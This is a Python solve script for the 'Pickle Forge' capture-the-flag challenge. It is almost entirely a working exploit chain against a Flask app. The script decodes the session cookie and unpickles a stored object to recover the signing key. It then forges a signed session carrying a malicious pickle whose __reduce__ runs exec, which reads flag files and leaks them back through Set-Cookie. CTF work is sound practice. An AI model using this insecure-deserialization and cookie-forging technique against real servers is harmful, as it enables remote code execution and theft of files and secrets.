#!/usr/bin/env python3
"""Pickle Forge (Shellmates) - full solve.

1. Start an SSO flow and read the Flask session cookie (payload is only
   zlib+JSON, no signature needed to inspect it).
2. The session holds a pickled OAuthFlow object whose client_secret is
   also reused as Flask's SECRET_KEY.
3. Forge a signed session whose flow value is a malicious pickle, then
   hit /login/callback to get the server to unpickle it (RCE).
4. The payload copies the flag into the session, which comes back in
   Set-Cookie; decode it with the same key.
"""
import base64
import http.cookiejar
import pickle
import re
import sys
import urllib.request
import zlib

from flask.sessions import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else \
    "https://uzeyf1vqudfb9rcc7q0tfp-misc-pickleforge.instances.bsides.shellmates.club"

# --- step 1: get a session cookie from the login flow -----------------------
jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
opener.open(BASE + "/login?return_url=%2F").read()

cookie = next(c.value for c in jar if c.name == "session")

def decode_unsigned(value):
    """zlib+JSON part of a Flask cookie, without verifying the signature."""
    part = value[1:].split(".")[0]
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))

session = __import__("json").loads(zlib.decompress(decode_unsigned(cookie)))
flow_key = next(k for k in session if k.startswith("am_sso_flow_"))
state = session["am_sso_csrf_token"]
flow_pickle = base64.b64decode(session[flow_key][" b"])

# --- step 2: recover the client_secret (= Flask SECRET_KEY) -----------------
class OAuthFlow:            # the class the server pickled from __main__
    pass

flow = pickle.loads(flow_pickle)
SECRET = flow.client_secret
print("[+] Flask SECRET_KEY =", SECRET)

def serializer():
    return URLSafeTimedSerializer(
        SECRET, salt="cookie-session",
        serializer=TaggedJSONSerializer(),
        signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"},
    )

# --- step 3: forge a session with a malicious pickle ------------------------
class RCE:
    def __reduce__(self):
        code = (
            "from flask import session\n"
            "import glob\n"
            "files = glob.glob('/flag*') + glob.glob('/app/**/*flag*', recursive=True)\n"
            "session['leak'] = ' ;; '.join(\n"
            "    p + '=' + open(p, errors='replace').read()[:300] for p in files[:5])\n"
        )
        return (exec, (code,))

forged = {
    "_permanent": True,
    "am_sso_csrf_token": state,
    flow_key: pickle.dumps(RCE(), protocol=4),
}
cookie = serializer().dumps(forged)

req = urllib.request.Request(
    BASE + "/login/callback?code=x&state=" + state,
    headers={"Cookie": "session=" + cookie},
)
try:
    resp = opener.open(req)
except urllib.error.HTTPError as e:
    resp = e

# --- step 4: read the flag back out of the returned session ----------------
out_cookie = resp.headers.get("Set-Cookie", "")
m = re.search(r"session=([^;]+)", out_cookie)
leaked = serializer().loads(m.group(1))
print("[+] leaked:", leaked.get("leak"))
flag = re.search(r"shellmates\{[^}]+\}", leaked.get("leak", ""))
print("[+] FLAG =", flag.group(0) if flag else "not found")
